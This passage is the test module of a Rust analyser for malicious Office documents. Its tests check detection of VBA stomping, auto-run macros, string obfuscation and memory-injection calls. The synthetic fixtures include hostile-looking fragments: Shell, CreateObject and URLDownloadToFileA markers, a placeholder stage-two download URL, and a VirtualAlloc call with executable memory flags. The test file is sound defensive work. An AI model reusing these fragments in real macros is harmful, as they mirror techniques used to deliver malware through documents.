        crate::cfb::samples::ole(&streams)
    }

    fn examined_file(data: &[u8]) -> DocumentFeatures {
        let file = cfb::File::open(data).unwrap();
        let mut features = DocumentFeatures::default();
        examine(&mut features, "", &file, "VBA");
        features
    }

    #[test]
    fn the_compiled_form_is_compared_with_the_source() {
        // As Excel wrote it: the two forms say the same
        let features = examined_file(COMPILED);
        assert_eq!(ids(&features), ["vba_macros"]);
        assert!(features.macros.iter().all(|module| module.pcode.is_empty()));

        // The same source written again: nothing is found
        let source = features.macros[0].source.clone();
        assert!(source.contains("myFunc2 = a & \"abc2\""));
        assert_eq!(ids(&examined_file(&with_source(&source))), ["vba_macros"]);

        // Another source that looks harmless: the texts of the compiled form are not in it
        let other = "Attribute VB_Name = \"Module1\"\r\nSub Macro1()\r\n  x = 1\r\nEnd Sub\r\n";
        let features = examined_file(&with_source(other));
        assert_eq!(ids(&features), ["vba_stomping", "vba_macros"]);
        assert_eq!(features.indicators[0].weight, 7);
        assert_eq!(
            features.indicators[0].evidence,
            ["Module1: only in the compiled form: \"abc\", \"abc2\""]
        );
        // What runs is in the report and is searched
        let listing = &features.macros[0].pcode;
        assert!(listing.starts_with("Line #0:\n\tFuncDefn (Sub Macro1())\nLine #1:\n\tLitStr 0x0001 \"w\"\n\tLd ActiveCell \n\tMemSt FormulaR1C1 \n"));
        assert!(listing.contains("\tFuncDefn (Function myFunc2(a As String))\n"));
        assert!(features.text.contains("Function myFunc2(a As String)"));
        assert!(features.text.contains("abc2"));

        // A source that was emptied: the names that the instructions use are given
        let emptied = "Attribute VB_Name = \"Module1\"\r\n";
        let features = examined_file(&with_source(emptied));
        assert_eq!(ids(&features), ["vba_stomping", "vba_macros"]);
        let evidence = &features.indicators[0].evidence[0];
        assert!(
            evidence.contains("ActiveCell") && evidence.contains("myFunc2"),
            "{evidence}"
        );
        assert_eq!(features.macros.len(), 1);
        assert!(features.macros[0].source.trim().ends_with("\"Module1\""));

        // Bytes that are cut off or changed do no harm
        for length in (0..COMPILED.len()).step_by(97) {
            if let Some(file) = cfb::File::open(&COMPILED[..length]) {
                examine(&mut DocumentFeatures::default(), "", &file, "VBA");
            }
        }
        let mut changed = COMPILED.to_vec();
        for at in (0..changed.len()).step_by(7) {
            let before = changed[at];
            changed[at] = before.wrapping_mul(31).wrapping_add(at as u8);
            if let Some(file) = cfb::File::open(&changed) {
                examine(&mut DocumentFeatures::default(), "", &file, "VBA");
            }
            if at % 3 != 0 {
                changed[at] = before;
            }
        }
    }

    #[test]
    fn the_kind_of_office_is_read() {
        assert!(!is_64bit(&[1, 0, 4, 0, 0, 0, 1, 0, 0, 0]));
        assert!(is_64bit(&[1, 0, 4, 0, 0, 0, 3, 0, 0, 0]));
        assert!(!is_64bit(&[1, 0, 0xff, 0xff, 0xff, 0xff, 3]));
        assert!(!is_64bit(&[]));
    }

    /// A project file whose compiled form has the given bytes in its list of names.
    fn with_compiled(modules: &[(&str, &str)], names: &[u8]) -> Vec<u8> {
        let mut streams = super::samples::project("VBA", modules);
        for (name, bytes) in streams.iter_mut() {
            if name.ends_with("_VBA_PROJECT") {
                bytes.extend(names);
            }
        }
        let streams: Vec<(&str, &[u8])> = streams
            .iter()
            .map(|(name, bytes)| (name.as_str(), bytes.as_slice()))
            .collect();
        crate::cfb::samples::ole(&streams)
    }

    #[test]
    fn words_that_the_compiled_form_alone_has_are_noted() {
        let wide: Vec<u8> = "\u{1}URLDownloadToFileA\u{1}"
            .encode_utf16()
            .flat_map(|unit| unit.to_le_bytes())
            .collect();
        let mut names = b"\x00\x05Shell\x00\x0cCreateObject\x00\x09Shellfish\x00MyShell\x00http://198.51.100.7/stage2.bin\x00".to_vec();
        names.extend(wide);

        // The source was replaced with a harmless one
        let data = with_compiled(
            &[("ThisDocument", "Attribute VB_Name = \"ThisDocument\"\r\nSub Hello()\r\n  MsgBox \"hello\"\r\nEnd Sub\r\n")],
            &names,
        );
        let file = cfb::File::open(&data).unwrap();
        let mut features = DocumentFeatures::default();
        examine(&mut features, "", &file, "VBA");
        assert_eq!(ids(&features), ["vba_stomping", "vba_macros"]);
        assert_eq!(
            features.indicators[0].evidence,
            ["Shell, CreateObject, URLDownloadToFileA"]
        );
        assert!(features.text.contains("http://198.51.100.7/stage2.bin"));

        // The source was emptied: the project is not taken for an empty one
        let data = with_compiled(
            &[("ThisDocument", "Attribute VB_Name = \"ThisDocument\"\r\n")],
            &names,
        );
        let file = cfb::File::open(&data).unwrap();
        let mut features = DocumentFeatures::default();
        examine(&mut features, "word/vbaProject.bin", &file, "VBA");
        assert_eq!(ids(&features), ["vba_stomping", "vba_macros"]);
        assert_eq!(
            features.indicators[0].evidence,
            ["word/vbaProject.bin: Shell, CreateObject, URLDownloadToFileA"]
        );

        // Source and compiled form that fit together
        let data = with_compiled(
            &[("Module1", "Attribute VB_Name = \"Module1\"\r\nSub Run()\r\n  Set o = CreateObject(\"WScript.Shell\")\r\n  Shell \"calc\"\r\n  URLDownloadToFileA 0, a, b, 0, 0\r\nEnd Sub\r\n")],
            &names,
        );
        let file = cfb::File::open(&data).unwrap();
        let mut features = DocumentFeatures::default();
        examine(&mut features, "", &file, "VBA");
        assert!(!ids(&features).contains(&"vba_stomping"));
    }

    #[test]
    fn hidden_text_and_calls_into_memory_are_noted() {
        let mut source =
            String::from("Attribute VB_Name = \"M\"\r\nSub Workbook_Open()\r\n x = \"\"");
        for number in 0..25 {
            source.push_str(&format!(" & Chr({})", 65 + number));
        }
        source.push_str(
            "\r\n p = VirtualAlloc(0, 4096, &H3000, &H40)\r\n y = StrReverse(x)\r\nEnd Sub\r\n",
        );
        let features = examined(&[("M", &source)]);
        assert_eq!(
            ids(&features),
            ["auto_run_macro", "macro_injects_code", "macro_obfuscation"]
        );
        assert_eq!(
            features.indicators[2].evidence,
            ["M: 25 calls of Chr, StrReverse"]
        );
    }

    #[test]
    fn a_declaration_over_two_lines_is_read_as_one() {
        // As the Emotet documents of 2020 have it
        let source = "Private Sub _\r\nDocument_open()\r\nA.B\r\nEnd Sub\r\n";
        let features = examined(&[("ThisDocument", source)]);
        assert_eq!(ids(&features), ["auto_run_macro", "macro_obfuscation"]);
        assert_eq!(
            features.indicators[0].evidence,
            ["ThisDocument: Document_open"]
        );
        assert_eq!(
            features.indicators[1].evidence,
            ["ThisDocument: 1 procedure(s) with the name on the line after Sub or Function"]
        );
        // A call that goes on in the next line is found as well
        let source = "Sub A()\r\nx = _\r\n  Shell _\r\n (\"calc\")\r\nEnd Sub\r\n";
        let features = examined(&[("M", source)]);
        assert_eq!(ids(&features), ["macro_runs_program"]);
        // An underscore in a name and a long line that goes on are nothing
        let source = "Sub A_()\r\nx = MsgBox(\"a\", _\r\n vbOKOnly)\r\nEnd Sub\r\n";
        assert!(ids(&examined(&[("M", source)])).is_empty());
    }

    #[test]
    fn characters_taken_with_mid_are_noted() {
        let mut source = String::from("Function F()\r\n");
        for at in 0..20 {
            source += &format!("c{at} = Mid _\r\n(Kq{at}x, {}, 1)\r\n", at * 7 + 3);
        }
        // The text can be put together first, and two characters can be taken
        source += "d = Mid(CStr(Ab1 + Cd2), 255, 2)\r\nEnd Function\r\n";
        let features = examined(&[("M", &source)]);
        assert_eq!(ids(&features), ["macro_obfuscation"]);
        assert_eq!(
            features.indicators[0].evidence,
            ["M: 21 pieces of one or two characters taken with Mid"]
        );
        // A loop over a text takes its characters at a place that is not a number
        let source = "Sub A()\r\nFor i = 1 To Len(s)\r\nc = Mid(s, i, 1)\r\nNext\r\nEnd Sub\r\n";
        assert!(ids(&examined(&[("M", source)])).is_empty());
    }

    #[test]
    fn modules_are_found_when_the_list_is_broken() {
        let source = "Attribute VB_Name = \"Hidden\"\r\nSub AutoExec()\r\nEnd Sub\r\n";
        let mut module = b"compiled bytes".to_vec();
        module.extend(compress(source.as_bytes()));
        let data = cfb::samples::ole(&[
            ("Macros/VBA/dir", b"not a list"),
            ("Macros/VBA/Hidden", &module),
            ("Macros/VBA/_VBA_PROJECT", b"\0Attribut"),
            ("Macros/PROJECT", b"\x01\x00\x00\0Attribut"),
        ]);
        let file = cfb::File::open(&data).unwrap();
        let mut features = DocumentFeatures::default();
        examine(&mut features, "invoice.doc", &file, "Macros/VBA");
        assert_eq!(ids(&features), ["vba_macros", "auto_run_macro"]);
        assert_eq!(features.macros[0].name, "invoice.doc: Hidden");

        // Nothing to read at all
        let empty = cfb::samples::ole(&[("VBA/dir", b"")]);
        let file = cfb::File::open(&empty).unwrap();
        let mut features = DocumentFeatures::default();
        examine(&mut features, "VBA", &file, "VBA");
        assert!(features.macros.is_empty());
        assert_eq!(ids(&features), ["vba_macros"]);
        assert_eq!(
            features.analysis_notes,
            ["VBA: the source of the macros could not be read"]
        );
    }
}
